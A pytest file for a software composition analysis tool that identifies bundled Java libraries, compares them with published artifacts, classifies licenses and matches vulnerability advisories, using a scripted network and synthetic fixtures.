"""End-to-end scans against a scripted network."""
import base64
import hashlib
import io
import json
import warnings
import zipfile

import pytest

from binwitness.comparison import compare_results
from binwitness.crosscheck import crosscheck, load_other
from binwitness.net import Net, NetError, OfflineMiss
from binwitness.output import cyclonedx, render_summary, write_all
from binwitness.scan import Options, scan

from binwitness import maven, reachability, upgrades

from helpers import ScriptedTransport, Served, make_jar, make_zip

# A delivery made of libraries only has nothing to search from.
NO_APPLICATION_CODE = {"finding": "not_analysed", "reason_code": "no_application_code",
                       "reason": reachability.NOT_ANALYSED["no_application_code"],
                       "judged": reachability.JUDGED_NOTHING}
# The delivery's unidentified jar is application code; its one class file is two bytes.
APPLICATION_UNREADABLE = {**NO_APPLICATION_CODE, "reason_code": "application_unreadable",
                          "reason": reachability.NOT_ANALYSED["application_unreadable"]}

PUBLISHED = make_jar("org.example", "lib", "1.0")
REBUILT = make_jar("org.example", "patched", "2.0", {"extra.txt": "local change"})
MODULES = "\n".join(f"{m}.version=4.1.54.Final" for m in ("netty-common", "netty-codec-http"))
NETTY_ALL = make_jar("io.netty", "netty-all", "4.1.54.Final", {"META-INF/io.netty.versions.properties": MODULES})
OWN = make_jar("com.acme", "service", "1.0-SNAPSHOT")


def sha1_b64(data):
    return base64.b64encode(hashlib.sha1(data).digest()).decode()


def advisory(osv_id, cve, package, severity="HIGH", fixed="9.9"):
    return {"id": osv_id, "aliases": [cve], "modified": "2024-01-01T00:00:00Z", "published": "2023-01-01T00:00:00Z",
            "summary": f"flaw in {package}", "database_specific": {"severity": severity},
            "affected": [{"package": {"ecosystem": "Maven", "name": package},
                          "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": fixed}]}]}]}


RECORDS = {
    "GHSA-aaaa": advisory("GHSA-aaaa", "CVE-2023-0001", "org.example:lib", "CRITICAL", "1.1"),
    "GHSA-bbbb": advisory("GHSA-bbbb", "CVE-2023-0002", "io.netty:netty-codec-http", "MODERATE", "4.1.77.Final"),
    "CVE-2023-0002": {**advisory("CVE-2023-0002", "GHSA-bbbb", "io.netty:netty-codec-http", "LOW"),
                      "aliases": ["GHSA-bbbb"]},
}
AFFECTED = {"org.example:lib": ["GHSA-aaaa"], "io.netty:netty-codec-http": ["GHSA-bbbb", "CVE-2023-0002"]}


def querybatch(method, url, body):
    queries = json.loads(body)["queries"]
    return {"results": [{"vulns": [{"id": i, "modified": RECORDS[i]["modified"]}
                                   for i in AFFECTED.get(q["package"]["name"], [])]} for q in queries]}


def package_query(method, url, body):
    """Every record of a package, the question upgrade advice asks."""
    name = json.loads(body)["package"]["name"]
    return {"vulns": [RECORDS[i] for i in AFFECTED.get(name, [])]}


def metadata(*versions):
    listed = "".join(f"<version>{v}</version>" for v in versions)
    return f"<metadata><versioning><versions>{listed}</versions></versioning></metadata>".encode()


def routes(**overrides):
    table = {
        "/systems/maven/packages/org.example%3Apatched/": {"licenses": ["non-standard"]},
        f"hash.value={sha1_b64(PUBLISHED).replace('+', '%2B').replace('/', '%2F').replace('=', '%3D')}": {
            "results": [{"version": {"versionKey": {"system": "MAVEN", "name": "org.example:lib", "version": "1.0"},
                                     "licenses": ["Apache-2.0"]}}]},
        f"hash.value={sha1_b64(NETTY_ALL).replace('+', '%2B').replace('/', '%2F').replace('=', '%3D')}": {
            "results": [{"version": {"versionKey": {"system": "MAVEN", "name": "io.netty:netty-all",
                                                    "version": "4.1.54.Final"}, "licenses": ["Apache-2.0"]}}]},
        "hash.value=": {"results": []},
        "solrsearch": {"response": {"docs": []}},
        "/org/example/patched/2.0/patched-2.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567  patched-2.0.jar",
        "/org/example/patched/2.0/patched-2.0.pom":
            b"<project><licenses><license><name>GNU General Public License v3</name></license></licenses></project>",
        "/systems/maven/packages/": {"licenses": ["Apache-2.0"]},
        "querybatch": querybatch,
        "/v1/vulns/": lambda m, url, b: RECORDS[url.rsplit("/", 1)[1]],
        "known_exploited": {"vulnerabilities": [{"cveID": "CVE-2023-0001", "dateAdded": "2024-02-02"}]},
        # After "querybatch", which contains this.
        "/v1/query": package_query,
        "/org/example/lib/maven-metadata.xml": metadata("1.0", "1.1", "2.0-RC1"),
        "/io/netty/netty-codec-http/maven-metadata.xml": metadata("4.1.54.Final", "4.1.77.Final"),
    }
    table.update(overrides)
    return table


@pytest.fixture
def delivery(tmp_path):
    bundle = make_zip({"lib/lib-1.0.jar": PUBLISHED, "lib/patched-2.0.jar": REBUILT,
                       "lib/netty-all-4.1.54.Final.jar": NETTY_ALL, "lib/service-1.0-SNAPSHOT.jar": OWN,
                       "lib/mystery.jar": make_zip({"a.class": b"\xca\xfe", "META-INF/LICENSE": "MIT License\n"})})
    path = tmp_path / "delivery.zip"
    path.write_bytes(bundle)
    return path


def run(tmp_path, delivery, transport, **options):
    net = Net(cache_dir=tmp_path / "cache", transport=transport, sleep=lambda s: None)
    return scan([delivery], net, Options(first_party_groups=("com.acme",), scan_js=False, **options),
                log=lambda m: None), net


def refuse(method, url, body):
    raise AssertionError(f"unexpected request {url}")


def test_maven_mirror_answers_for_central(tmp_path, delivery):
    direct, _ = run(tmp_path / "direct", delivery, ScriptedTransport(routes()))
    transport = ScriptedTransport({"repo1.maven.org": refuse, **routes()})
    net = Net(cache_dir=tmp_path / "cache", transport=transport, sleep=lambda s: None,
              mirrors={maven.CENTRAL: "https://mirror.example/central"})
    mirrored = scan([delivery], net, Options(first_party_groups=("com.acme",), scan_js=False), log=lambda m: None)
    assert mirrored["components"] == direct["components"]
    assert any(url.startswith("https://mirror.example/central/org/example/patched/") for _, url, _ in transport.calls)
    assert "mirror.example" in mirrored["data_sources"]["online"]
    assert mirrored["options"]["mirrors"] == {maven.CENTRAL: "https://mirror.example/central"}
    offline = Net(cache_dir=tmp_path / "cache", offline=True, transport=lambda *a: refuse(*a[:3]))
    with pytest.raises(OfflineMiss):
        offline.get(f"{maven.CENTRAL}/org/example/patched/2.0/patched-2.0.pom")


def test_scan_identifies_with_evidence(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    by_name = {c["name"]: c for c in result["components"]}
    lib = by_name["org.example:lib"]
    assert lib["confidence"] == "exact" and lib["files"][0]["published"] == "identical"
    assert lib["license"] == {"expressions": ["Apache-2.0"], "source": "deps.dev", "family": "permissive"}
    patched = by_name["org.example:patched"]
    assert patched["confidence"] == "declared" and patched["files"][0]["published"] == "differs"
    assert patched["license"] == {"names": ["GPL-3.0"], "source": "Maven Central POM", "family": "strong-copyleft"}
    module = by_name["io.netty:netty-codec-http"]
    assert module["contained_in"] == ["pkg:maven/io.netty/netty-all@4.1.54.Final"] and module["files"] == []
    assert [u["filename"] for u in result["unidentified"]] == ["mystery.jar"]
    assert result["unidentified"][0]["license"] == {"names": ["MIT"], "source": "jar: META-INF/LICENSE",
                                                    "family": "permissive"}
    assert [f["filename"] for f in result["first_party"]] == ["service-1.0-SNAPSHOT.jar"]


def test_scan_vulnerabilities_are_deduplicated_by_cve(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    table = result["vulnerabilities"]
    assert sorted(table) == ["CVE-2023-0001", "CVE-2023-0002"]
    assert table["CVE-2023-0002"]["severity"] == "MEDIUM"          # the higher of the two records
    assert sorted(table["CVE-2023-0002"]["osv_ids"]) == ["CVE-2023-0002", "GHSA-bbbb"]
    assert table["CVE-2023-0001"]["kev_date_added"] == "2024-02-02"
    assert table["CVE-2023-0001"]["affects"] == {"pkg:maven/org.example/lib@1.0": {
        "fixed": ["1.1"], "malicious": False, "reachability": APPLICATION_UNREADABLE}}
    summary = result["summary"]
    assert summary["vulnerabilities"]["by_severity"]["CRITICAL"] == 1
    assert summary["jars"]["differ_from_published"] == 1


def test_offline_replays_the_cache_and_reports_misses(tmp_path, delivery):
    run(tmp_path, delivery, ScriptedTransport(routes()))
    silent = ScriptedTransport()
    net = Net(cache_dir=tmp_path / "cache", offline=True, transport=silent)
    result = scan([delivery], net, Options(first_party_groups=("com.acme",), scan_js=False), log=lambda m: None)
    assert silent.calls == []
    assert sorted(result["vulnerabilities"]) == ["CVE-2023-0001", "CVE-2023-0002"]
    with pytest.raises(OfflineMiss):
        net.get("https://example.invalid/never-fetched")


def test_retries_then_gives_up(tmp_path):
    attempts = []

    def flaky(method, url, body, headers):
        attempts.append(url)
        if len(attempts) < 3:
            raise OSError("network unreachable")
        return 200, b"{}", {}

    net = Net(cache_dir=tmp_path, transport=flaky, sleep=lambda s: None)
    assert net.get_json("https://example.invalid/x") == {}
    assert len(attempts) == 3
    down = Net(cache_dir=tmp_path, transport=lambda *a: (503, b"", {}), sleep=lambda s: None, retries=2)
    with pytest.raises(NetError):
        down.get("https://example.invalid/y")


def test_outputs(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    paths = write_all(result, tmp_path / "out")
    assert all(p.exists() for p in paths)
    bom = cyclonedx(result)
    assert bom["specVersion"] == "1.5"
    refs = {c["bom-ref"] for c in bom["components"]}
    assert all(a["ref"] in refs for v in bom["vulnerabilities"] for a in v["affects"])


def test_crosscheck_classifies_the_other_tools_extra_findings(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    other = tmp_path / "other.csv"
    other.write_text("component,version,vulnerability\n"
                     "org.example:lib,1.0,CVE-2023-0001\n"
                     "org.example:lib,1.0,CVE-2023-9001\n"        # advisory for a sibling module
                     "org.example:lib,1.0,CVE-2023-9002\n"        # unreviewed, no package
                     "io.netty:netty-all,4.1.54.Final,CVE-2023-9003\n"   # names a bundled module
                     "org.example:lib,1.0,VENDOR-2023-77\n"
                     "io.netty:netty-codec-http,4.1.54.Final,CVE-2023-0002|VENDOR-2023-78\n"   # paired ids
                     "io.netty:netty-codec-http,4.1.54.Final,\n", encoding="utf-8")

    def advisories(method, url, body):
        if "CVE-2023-9001" in url and "type=reviewed" in url:
            return [{"ghsa_id": "GHSA-x1", "vulnerabilities": [
                {"package": {"ecosystem": "maven", "name": "org.example:lib-extras"},
                 "vulnerable_version_range": "< 2.0"}]}]
        if "CVE-2023-9002" in url and "type=unreviewed" in url:
            return [{"ghsa_id": "GHSA-x2", "vulnerabilities": []}]
        if "CVE-2023-9003" in url and "type=reviewed" in url:
            return [{"ghsa_id": "GHSA-x3", "vulnerabilities": [
                {"package": {"ecosystem": "maven", "name": "io.netty:netty-codec-http"},
                 "vulnerable_version_range": "< 4.1.60.Final"}]}]
        return []

    net = Net(cache_dir=tmp_path / "cache", transport=ScriptedTransport({"api.github.com": advisories}),
              sleep=lambda s: None)
    report = crosscheck(result, load_other(str(other)), net)
    classes = {x["id"]: x["class"] for x in report["only_theirs"]}
    assert classes == {"CVE-2023-9001": "same-project-other-module", "CVE-2023-9002": "unattributed",
                       "CVE-2023-9003": "bundled-module", "VENDOR-2023-77": "tool-specific-id"}
    assert report["summary"]["findings_in_both"] == 2
    assert load_other(str(other))[("maven", "io.netty:netty-codec-http", "4.1.54.Final")] == {"CVE-2023-0002"}
    assert [x["id"] for x in report["only_ours"]] == []


def test_a_rerun_refetches_only_records_that_really_changed(tmp_path, delivery):
    def batch_at(stamp):
        def answer(method, url, body):
            queries = json.loads(body)["queries"]
            return {"results": [{"vulns": [{"id": i, "modified": stamp} for i in AFFECTED.get(q["package"]["name"], [])]}
                                for q in queries]}
        return answer

    # The record carries nanoseconds, querybatch the same instant in microseconds.
    precise = {i: {**r, "modified": "2024-01-01T00:00:00.123456789Z"} for i, r in RECORDS.items()}
    table = routes(querybatch=batch_at("2024-01-01T00:00:00.123456Z"),
                   **{"/v1/vulns/": lambda m, url, b: precise[url.rsplit("/", 1)[1]]})
    run(tmp_path, delivery, ScriptedTransport(table))
    again = ScriptedTransport(table)
    run(tmp_path, delivery, again)
    assert again.calls == []

    newer = ScriptedTransport({**table, "querybatch": batch_at("2024-03-01T00:00:00Z")})
    net = Net(cache_dir=tmp_path / "cache", transport=newer, sleep=lambda s: None, max_age_hours=0)
    scan([delivery], net, Options(first_party_groups=("com.acme",), scan_js=False), log=lambda m: None)
    assert sum("/v1/vulns/" in c[1] for c in newer.calls) == len(RECORDS)


def test_a_jar_shipped_inside_an_unmodified_release_is_not_reported_as_modified(tmp_path):
    inner = make_jar("org.example", "inner", "1.0", {"Inner.class": b"\xca\xfe"})
    outer = make_jar("org.example", "outer", "1.0", {"inner-1.0.jar": inner})
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"lib/outer-1.0.jar": outer}))
    outer_hash = sha1_b64(outer).replace("+", "%2B").replace("/", "%2F").replace("=", "%3D")
    table = {f"hash.value={outer_hash}": {"results": [{"version": {
                 "versionKey": {"system": "MAVEN", "name": "org.example:outer", "version": "1.0"},
                 "licenses": ["Apache-2.0"]}}]},
             # upstream's build of inner differs from the inner-1.0.jar it published separately
             "/org/example/inner/1.0/inner-1.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567  inner-1.0.jar",
             **routes()}
    result, _ = run(tmp_path, path, ScriptedTransport(table))
    files = {f["filename"]: f for c in result["components"] for f in c["files"]}
    assert (files["outer-1.0.jar"]["published"], files["outer-1.0.jar"]["confidence"]) == ("identical", "exact")
    assert (files["inner-1.0.jar"]["published"], files["inner-1.0.jar"]["confidence"]) == ("inside-published",
                                                                                           "declared")
    assert result["summary"]["jars"]["differ_from_published"] == 0


def test_a_declared_jar_matching_the_published_checksum_is_exact(tmp_path):
    jar = make_jar("org.example", "unindexed", "1.0")
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"lib/unindexed-1.0.jar": jar}))
    sha1 = hashlib.sha1(jar).hexdigest()
    table = {"/org/example/unindexed/1.0/unindexed-1.0.jar.sha1": f"{sha1}  unindexed-1.0.jar".encode(), **routes()}
    result, _ = run(tmp_path, path, ScriptedTransport(table))
    (component,) = result["components"]
    assert component["confidence"] == "exact"
    assert (component["files"][0]["confidence"], component["files"][0]["published"]) == ("exact", "identical")


def published(data, name, version):
    """The answer that says a registry publishes this very file."""
    group, artifact = name.split(":")
    return {**hash_route(data, name, version),
            f"/{group.replace('.', '/')}/{artifact}/maven-metadata.xml": metadata(version)}


def outer_with(inner_name, inner, classes="org/example/outer/Outer.class"):
    return make_jar("org.example", "outer", "1.0", {classes: b"\xca\xfe\xba\xbe", inner_name: inner})


def test_a_library_shaded_into_a_jar_known_by_its_hash_is_still_listed(tmp_path):
    """guice's jar carries one pom.properties, cglib's."""
    guice = make_zip({"META-INF/maven/org.example/lib/pom.properties": "groupId=org.example\nartifactId=lib\nversion=1.0\n",
                      "META-INF/maven/org.example/lib/pom.xml": "<project><licenses><license><name>GNU General Public License v3"
                      "</name></license></licenses><dependencies><dependency><groupId>x</groupId><artifactId>y</artifactId>"
                      "<version>1</version></dependency></dependencies></project>",
                      "com/google/inject/Guice.class": b"\xca\xfe\xba\xbe"})
    result, _ = copies_scan(tmp_path, {"lib/guice-4.0.jar": guice}, published(guice, "com.google.inject:guice", "4.0"))
    found = {c["name"]: c for c in result["components"]}
    assert set(found) == {"com.google.inject:guice", "org.example:lib"}
    assert found["org.example:lib"]["contained_in"] == ["pkg:maven/com.google.inject/guice@4.0"]
    assert set(result["vulnerabilities"]) == {"CVE-2023-0001"}
    # The pom.xml is the library's: neither its license nor its dependencies are guice's.
    assert "declared_license" not in found["com.google.inject:guice"] and \
        "GPL" not in str(found["com.google.inject:guice"]["license"])
    assert "dependencies" not in found["com.google.inject:guice"]["files"][0]


def test_a_jar_s_own_coordinates_under_another_groupid_or_version_are_not_a_library_in_it(tmp_path):
    for declared in (("org.example", "agent", "2.0"), ("org.example", "tool", "2.0-SNAPSHOT")):
        (tmp_path / declared[1]).mkdir()
        jar = make_jar(*declared, {"org/example/T.class": b"\xca\xfe\xba\xbe" + declared[1].encode()})
        result, _ = copies_scan(tmp_path / declared[1], {"lib/tool-2.0.jar": jar}, published(jar, "org.example:tool", "2.0"))
        assert [c["name"] for c in result["components"]] == ["org.example:tool"]


def test_a_library_shaded_into_an_unknown_jar_inside_a_known_one_is_still_listed(tmp_path):
    shaded = make_zip({f"META-INF/maven/{g}/{a}/pom.properties": f"groupId={g}\nartifactId={a}\nversion=1.0\n"
                       for g, a in [("org.example", "lib"), ("org.example", "other")]})
    outer = outer_with("inner/agent.jar", shaded)
    result, _ = copies_scan(tmp_path, {"lib/outer-1.0.jar": outer}, published(outer, "org.example:outer", "1.0"))
    assert {c["name"] for c in result["components"]} == {"org.example:outer", "org.example:lib", "org.example:other"}
    assert set(result["vulnerabilities"]["CVE-2023-0001"]["affects"]) == {"pkg:maven/org.example/lib@1.0"}
    assert result["unidentified"] == [] and result["summary"]["jars"]["inside_identified_libraries"] == 1


def left_of(*coordinates, at="tool-6.0/"):
    """What is left of jars that were unpacked into one folder."""
    return {f"{at}META-INF/maven/{g}/{a}/pom.properties": f"groupId={g}\nartifactId={a}\nversion={v}\n".encode()
            for g, a, v in coordinates} | {f"{at}org/example/A.class": b"\xca\xfe\xba\xbe"}


@pytest.mark.parametrize("packed", [None, "tool.zip"])
def test_jars_that_were_unpacked_into_one_folder_are_listed(tmp_path, packed):
    """LanguageTool 6.0 has its 32 language modules in one folder like this, with the libraries in jars beside them."""
    files = left_of(("org.example", "lib", "1.0"), ("org.example", "other", "2.0"))
    result, _ = copies_scan(tmp_path, {packed: make_zip(files)} if packed else files, {})
    top = "tool.zip!/" if packed else ""
    assert {(c["name"], c["version"]): (c["confidence"], c["files"], c["contained_in"]) for c in result["components"]} == dict.fromkeys(
        [("org.example:lib", "1.0"), ("org.example:other", "2.0")], ("declared", [], []))
    (library,) = [c for c in result["components"] if c["name"] == "org.example:lib"]
    assert [at.endswith(top + "tool-6.0/META-INF/maven/org.example/lib/pom.properties") for at in library["locations"]] == [True]
    assert set(result["vulnerabilities"]["CVE-2023-0001"]["affects"]) == {"pkg:maven/org.example/lib@1.0"}


@pytest.mark.parametrize("packed", [False, True])
def test_a_war_is_listed_and_what_was_merged_into_it(tmp_path, packed):
    """Advisories name JSPWiki's war and none of its jars. The console of Artemis has hawtio's war merged into its own."""
    war = {name.removeprefix("tool-6.0/"): content for name, content in left_of(
        ("org.example", "lib", "1.0"), ("net.shop", "console", "3.0"), ("com.acme", "ours", "1")).items()} | {"WEB-INF/lib/patched-2.0.jar": REBUILT}
    files = {"web/console.war": make_zip(war)} if packed else {f"web/console/{name}": content for name, content in war.items()}
    result, _ = copies_scan(tmp_path, files, {})
    assert {c["name"] for c in result["components"]} == {"org.example:patched", "org.example:lib", "net.shop:console"}
    assert set(result["vulnerabilities"]["CVE-2023-0001"]["affects"]) == {"pkg:maven/org.example/lib@1.0"}


def test_coordinates_that_cannot_be_read_are_told_of(tmp_path):
    """What they were of is not listed then."""
    whole = left_of(("org.example", "lib", "1.0"), ("org.example", "other", "2.0"))
    broken = "tool-6.0/META-INF/maven/org.example/lib/pom.properties"
    old, _ = copies_scan(tmp_path / "old", whole, {})
    new, _ = copies_scan(tmp_path / "new", whole | {broken: b"\0" * 40}, {})
    assert {c["name"] for c in new["components"]} == {"org.example:other"}
    (at,) = new["not_read"]
    assert at.endswith(broken) and [w for w in new["warnings"] if broken in w] == [f"{at}: states no groupId, artifactId and version"]
    assert new["summary"]["incomplete"]["files_not_read"] == 1
    (finding,) = [f for f in compare_results(old, new)["findings"] if f["package"] == "org.example:lib"]
    assert finding["status"] == "unconfirmed"


def test_an_unknown_jar_of_another_project_inside_a_known_one_is_named(tmp_path):
    """Jenkins' antisamy plugin carries owasp-html-sanitizer-r88.jar, which no registry has."""
    foreign, own, resources = (make_zip({path: b"\xca\xfe\xba\xbe" + path.encode()})
                               for path in ("org/owasp/html/Sanitizer.class", "org/example/sizeof/Agent.class", "messages.txt"))
    outer = make_jar("org.example", "outer", "1.0", {"org/example/outer/Outer.class": b"\xca\xfe\xba\xbe", "WEB-INF/lib/sanitizer-r88.jar": foreign,
                                                     "sizeof-agent.jar": own, "data.jar": resources})
    result, _ = copies_scan(tmp_path, {"lib/outer-1.0.jar": outer}, published(outer, "org.example:outer", "1.0"))
    (unknown,) = result["unidentified"]
    assert unknown["filename"] == "sanitizer-r88.jar" and result["summary"]["jars"]["inside_identified_libraries"] == 2


def test_a_shared_namespace_does_not_make_a_nested_jar_its_hosts_own(tmp_path):
    """Hundreds of projects are under org.apache; and a package of one name (ognl) is as much a project's."""
    def jar(name):
        return make_zip({name: b"\xca\xfe\xba\xbe" + name.encode()})
    outer = make_jar("org.apache.camel", "camel-core", "3.20.0", {
        "org/apache/camel/Camel.class": b"\xca\xfe\xba\xbe", "lib/log4j-custom.jar": jar("org/apache/logging/log4j/Logger.class"),
        "lib/ognl-custom.jar": jar("ognl/Ognl.class"), "lib/agent.jar": jar("org/apache/camel/agent/Agent.class")})
    result, _ = copies_scan(tmp_path, {"lib/camel-core-3.20.0.jar": outer}, published(outer, "org.apache.camel:camel-core", "3.20.0"))
    assert {u["filename"] for u in result["unidentified"]} == {"log4j-custom.jar", "ognl-custom.jar"}


def test_an_unknown_jar_inside_a_library_that_was_changed_is_named(tmp_path):
    outer = outer_with("lib/agent.jar", make_zip({"org/example/Agent.class": b"\xca\xfe\xba\xbe"}))
    table = {"/org/example/outer/1.0/outer-1.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567"}
    result, _ = copies_scan(tmp_path, {"lib/outer-1.0.jar": outer}, table)
    assert [c["files"][0]["published"] for c in result["components"]] == ["differs"]
    assert [u["filename"] for u in result["unidentified"]] == ["agent.jar"]


def test_a_failed_lookup_of_a_jar_inside_a_known_one_is_told(tmp_path):
    inner = make_zip({"org/example/Agent.class": b"\xca\xfe\xba\xbe"})
    outer = outer_with("lib/agent.jar", inner)
    broken = {next(iter(hash_route(inner, "x:y", "1"))): lambda m, u, b: Served(b"", 500)}
    result, _ = copies_scan(tmp_path, {"lib/outer-1.0.jar": outer}, {**published(outer, "org.example:outer", "1.0"), **broken})
    (unknown,) = result["unidentified"]
    assert unknown["reason"].startswith("registry lookup failed") and result["summary"]["incomplete"]["jars_not_looked_up"] == 1


def test_the_log_counts_the_jars_that_nobody_could_be_asked_about(tmp_path):
    """What one that declares its coordinates is called is known whether or not the registry answers."""
    (tmp_path / "lib").mkdir()
    (tmp_path / "lib" / "lib-1.0.jar").write_bytes(make_jar("org.example", "lib", "1.0"))
    (tmp_path / "lib" / "agent.jar").write_bytes(make_zip({"org/example/Agent.class": b"\xca\xfe\xba\xbe" * 400}))
    (tmp_path / "lib" / "broken.jar").write_bytes(b"PK\x03\x04" + b"cut off" * 400)     # nobody who is asked can tell what cannot be read
    for offline in (False, True):
        said = []
        net = Net(cache_dir=tmp_path / f"cache-{offline}", transport=ScriptedTransport(routes(**{"hash.value=": Served(b"", 500)})),
                  sleep=lambda s: None, offline=offline)
        result = scan([tmp_path / "lib"], net, Options(vulnerabilities=False), log=said.append)
        assert [line for line in said if line.startswith("identified jars: ")] == ["identified jars: 1 of 3; not looked up: 1"], offline
        assert result["summary"]["incomplete"]["jars_not_looked_up"] == 1


SIGN_IN = b"<html><body>Corporate Proxy Sign In</body></html>"


@pytest.mark.parametrize("name, data, options", [
    ("bundle.jar", make_zip({f"META-INF/maven/org.{a}/{a}/pom.properties": f"groupId=org.{a}\nartifactId={a}\nversion=1.0\n" for a in "xy"}), {}),
    ("service-1.2.3.jar", make_zip({"org/unique/Service.class": b"\xca\xfe\xba\xbe"}), {"class_search": True})])
def test_a_jar_whose_contents_could_not_be_compared_was_not_looked_up(tmp_path, name, data, options):
    asked = {"q=fc": SIGN_IN, "repo1.maven.org": SIGN_IN}
    result, _ = copies_scan(tmp_path / "a", {name: data}, asked, **options)
    (unknown,) = result["unidentified"]
    assert unknown["reason"].startswith("registry lookup failed") and result["summary"]["incomplete"]["jars_not_looked_up"] == 1
    result, _ = copies_scan(tmp_path / "b", {name: data}, {}, **options)
    (unknown,) = result["unidentified"]
    assert unknown["reason"].startswith("no registry has this file") and "jars_not_looked_up" not in result["summary"]["incomplete"]


def test_a_library_added_to_a_java_runtime_is_a_component(tmp_path):
    home = "opt/jdk/jre/lib/"
    nested = make_zip({f"META-INF/maven/org.example/{a}/pom.properties": f"groupId=org.example\nartifactId={a}\nversion=1.0\n"
                       for a in ("other", "another")})
    files = {home + "rt.jar": make_zip({"java/lang/Object.class": b"\xca\xfe\xba\xbe"}), home + "ext/lib-1.0.jar": PUBLISHED,
             home + "ext/vendor.jar": make_zip({"sun/x/Vendor.class": b"\xca\xfe\xba\xbe"}), home + "ext/fat.jar": nested}
    result, _ = copies_scan(tmp_path, files, {})
    assert {c["name"] for c in result["components"]} == {"org.example:lib", "org.example:other", "org.example:another"}
    assert set(result["vulnerabilities"]) == {"CVE-2023-0001"}
    assert result["summary"]["jars"]["skipped_java_runtime"] == 2
    assert [u["filename"] for u in result["unidentified"]] == ["fat.jar"]


def test_a_jar_nothing_knows_in_a_java_runtime_is_the_runtimes_only_when_its_classes_are(tmp_path):
    """A folder named jvm may be the application's own, and an agent somebody wrote may be in jre/lib/ext."""
    def jar(*names):
        return make_zip({name: b"\xca\xfe\xba\xbe" + name.encode() for name in names})
    ext = "opt/jdk/jre/lib/ext/"
    files = {ext + "ibmjce.jar": jar("com/ibm/crypto/provider/IBMJCE.class", "javax/crypto/A.class"), ext + "ssl.jar": jar("org/openjsse/A.class"),
             ext + "agent.jar": jar("com/corp/Agent.class"), ext + "both.jar": jar("sun/x/A.class", "org/lib/B.class"),
             ext + "notes.jar": jar("notes.txt"), ext + "mail.jar": jar("javax/mail/A.class", "com/sun/mail/B.class"), "deploy/jvm/java-service/app.jar": jar("com/corp/App.class"),
             "usr/lib/jvm/java-8/lib/missioncontrol/plugins/org.example.jar": jar("org/example/ui/A.class")}
    result, _ = copies_scan(tmp_path, files, {})
    assert {u["filename"] for u in result["unidentified"]} == {"agent.jar", "both.jar", "notes.jar", "mail.jar", "app.jar"}
    assert result["summary"]["jars"]["skipped_java_runtime"] == 3


def test_a_library_shaded_into_a_jar_added_to_a_java_runtime_is_listed(tmp_path):
    jar = make_jar("org.example", "lib", "1.0", {"com/corp/Agent.class": b"\xca\xfe\xba\xbe"})
    table = {"/org/example/lib/1.0/lib-1.0.jar.sha1": hashlib.sha1(PUBLISHED).hexdigest().encode(), "/org/example/lib/1.0/lib-1.0.jar": PUBLISHED}
    result, _ = copies_scan(tmp_path, {"opt/jre/lib/ext/agent.jar": jar}, table)
    assert [c["name"] for c in result["components"]] == ["org.example:lib"] and [u["filename"] for u in result["unidentified"]] == ["agent.jar"]


def test_a_copy_in_a_java_runtime_adds_its_place_to_the_library(tmp_path):
    files = {"opt/jdk/jre/lib/rt.jar": make_zip({"a": "b"}), "opt/jdk/jre/lib/ext/lib-1.0.jar": PUBLISHED, "app/lib/lib-1.0.jar": PUBLISHED}
    result, _ = copies_scan(tmp_path, files, {})
    (component,) = result["components"]
    assert len(component["files"][0]["locations"]) == 2 and result["summary"]["jars"]["distinct_files"] == 1


POM = "groupId=org.example\nartifactId=rezipped\nversion=3.0\n"
CONTENTS = {"org/example/Lib.class": b"\xca\xfe\xba\xbe" + bytes(range(256)) * 4, "org/example/messages.txt": "hello"}
RELEASE = make_zip({"META-INF/": b"", "META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nBundle-Version: 3.0\r\n\r\n",
                    "META-INF/maven/org.example/rezipped/pom.properties": POM, "org/": b"", "org/example/": b"",
                    **CONTENTS})


def rezipped_scan(tmp_path, local, release=RELEASE):
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"BOOT-INF/lib/rezipped-3.0.jar": local}))
    table = {"/org/example/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
             "/org/example/rezipped/3.0/rezipped-3.0.jar": release, **routes()}
    result, _ = run(tmp_path, path, ScriptedTransport(table))
    (file,) = [f for c in result["components"] for f in c["files"]]
    return result, file


@pytest.mark.parametrize("tail, ranges", [(maven.TAIL, True), (64, True), (maven.TAIL, False)],
                         ids=["directory-in-tail", "second-request", "server-ignores-range"])
def test_a_rezipped_jar_with_unchanged_entries_is_repackaged_not_modified(tmp_path, monkeypatch, tail, ranges):
    monkeypatch.setattr(maven, "TAIL", tail)
    # What a fat-jar build does to its dependencies: directories dropped, manifest rewritten, entries re-dated.
    local = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: repacker\r\n\r\n",
                      "META-INF/maven/org.example/rezipped/pom.properties": POM, **CONTENTS})
    result, file = rezipped_scan(tmp_path, local, Served(RELEASE, ranges))
    assert (file["published"], file["confidence"]) == ("repackaged", "content")
    assert file["comparison"]["packaging_only"] == ["META-INF/MANIFEST.MF"]
    assert file["comparison"]["counts"] == {"changed": 0, "added": 0, "removed": 0}
    assert (result["summary"]["jars"]["differ_from_published"], result["summary"]["jars"]["repackaged"]) == (0, 1)


def test_a_rezipped_jar_with_a_changed_class_still_differs_and_names_it(tmp_path):
    local = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                      "META-INF/maven/org.example/rezipped/pom.properties": POM,
                      **CONTENTS, "org/example/Lib.class": b"\xca\xfe\xba\xbe patched", "org/example/Extra.class": b"x"})
    result, file = rezipped_scan(tmp_path, local, Served(RELEASE))
    assert file["published"] == "differs"
    assert (file["comparison"]["changed"], file["comparison"]["added"]) == (["org/example/Lib.class"],
                                                                            ["org/example/Extra.class"])
    assert result["summary"]["jars"]["differ_from_published"] == 1


def test_a_class_edited_under_its_old_crc_is_not_taken_for_a_repackaging(tmp_path):
    local = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                      "META-INF/maven/org.example/rezipped/pom.properties": POM, **CONTENTS})
